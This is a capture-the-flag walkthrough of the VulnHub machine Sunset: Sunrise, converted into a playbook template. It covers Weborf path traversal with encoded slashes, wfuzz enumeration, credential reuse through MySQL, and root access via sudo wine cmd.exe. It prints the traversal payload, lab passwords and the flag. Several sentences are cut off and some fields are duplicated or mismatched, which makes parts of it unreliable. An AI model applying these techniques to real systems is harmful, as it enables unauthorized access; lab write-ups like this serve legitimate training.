# Sunset: Sunrise

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-73E3AC4860D84A12`
> Repository: ChrisPritchard/ctf-writeups
> Original path: vulnhub/06-sunset-sunrise.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/06-sunset-sunrise.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

A quick nmap over all ports only revealed 22, 80, 3306 and 8080 open. No FTP this time. Port 80 is hosting some sort of default nginx file, while 8080 seems to be hosting the var/www folder using something called Weborf/0.12.2. It showed html/ and when I clicked through, it contained index.nginx-debian.html that showed the same content as port 80. Looking up Weborf with that version, it is vulnerable to path traversal when using encoding slashes, and testing this proved I could navigate throughout the machine.

## Concept

A quick nmap over all ports only revealed 22, 80, 3306 and 8080 open. No FTP this time. Port 80 is hosting some sort of default nginx file, while 8080 seems to be hosting the var/www folder using something called Weborf/0.12.2. It showed html/ and when I clicked through, it contained index.nginx-debian.html that showed the same content as port 80. Looking up Weborf with that version, it is vulnerable to path traversal when using encoding slashes, and testing this proved I could navigate throughout the machine.

## Objective

Reproduce the documented solution for Sunset: Sunrise and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploring and wfuzz
- Mysql and sunrise
- Wine, CMD.exe, type

## Tools

nmap, dirb, file

## Phases

### analysis: Exploring and wfuzz

I browsed around the machine, but couldn't find anything. I could reach the weborf home directory, but couldn't see anything in there. Following a hint, I decided to use wfuzz on it. The path to show the directory was http://{target_ip}:8080/..%2f..%2fhome%2fweborf%2f, and a useful wordlist for local user directory fuzzing is /usr/share/wordlists/dirb/common.txt on kali. The following wfuzz command found several files: wfuzz -w /usr/share/wordlists/dirb/common.txt --sc 200 http://{target_ip}:8

Documented artifact:
********************************************************
* Wfuzz 2.4 - The Web Fuzzer                           *
********************************************************

Target: http://{target_ip}:8080/..%2f..%2fhome%2fweborf%2fFUZZ
Total requests: 4614

===================================================================
ID           Response   Lines    Word     Chars       Payload                                                                                                                          
===================================================================

000000001:   200        2 L      18 W     439 Ch      ""                                                                                                                               
000000003:   200        113 L    483 W    3526 Ch     ".bashrc"                                                                                                                        
000000016:   200        2 L

**Expected:** show databases;
ALTER USER 'weborf'@'localhost' IDENTIFIED BY 'iheartrainbows44';

### analysis: Mysql and sunrise

Once in as weborb, I looked around. Couldn't sudo -l, and my already thorough exploration told me little else was around. However, the entry above from the history table told me that while weborf couldn't connect to sql remotely, it could locally. mysql -p plus the same password iheartrainbows44 got me in to mysql, and I selected from the users table: I was able to use the above password to su sunrise.

Documented artifact:
MariaDB [(none)]> select user, password from mysql.user;
+---------+-------------------------------------------+
| user    | password                                  |
+---------+-------------------------------------------+
| root    | *C7B6683EEB8FF8329D8390574FAA04DD04B87C58 |
| sunrise | thefutureissobrightigottawearshades       |
| weborf  | *A76018C6BB42E371FD7B71D2EC6447AE6E37DB28 |
+---------+-------------------------------------------+
3 rows in set (0.000 sec)

MariaDB [(none)]>

### analysis: Wine, CMD.exe, type

sudo -l revealed that sunrise could run /usr/bin/wine, a program for running windows executables under windows. Inside the sunrise home directory I had already discovered .wine, containing a windows file system. Using sudo /usr/bin/wine cmd.exe I was able to start a windows command prompt, helpfully running as root on the windows system. I had also discovered that the z: wine drive was hosting the linux file system, so used window's equivalent of cat, type.exe to read the root flag (after using

Documented artifact:
Z:\>cd root

Z:\root>type root.txt
            ^^                   @@@@@@@@@
       ^^       ^^            @@@@@@@@@@@@@@@
                            @@@@@@@@@@@@@@@@@@              ^^
                           @@@@@@@@@@@@@@@@@@@@
 ~~~~ ~~ ~~~~~ ~~~~~~~~ ~~ &&&&&&&&&&&&&&&&&&&& ~~~~~~~ ~~~~~~~~~~~ ~~~
 ~         ~~   ~  ~       ~~~~~~~~~~~~~~~~~~~~ ~       ~~     ~~ ~
   ~      ~~      ~~ ~~ ~~  ~~~~~~~~~~~~~ ~~~~  ~     ~~~    ~ ~~~  ~ ~~
   ~  ~~     ~         ~      ~~~~~~  ~~ ~~~       ~~ ~ ~~  ~~ ~
 ~  ~       ~ ~      ~           ~~ ~~~~~~  ~      ~~  ~             ~~
       ~             ~        ~      ~      ~~   ~             ~

Thanks for playing! - Felipe Winsnes (@whitecr0wz)

24edb59d21c273c033aa6f1689b0b18c

Z:\root>

**Expected:** revealed that sunrise could run /usr/bin/wine, a program for running windows executables under windows.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `vulnhub/06-sunset-sunrise.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/06-sunset-sunrise.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
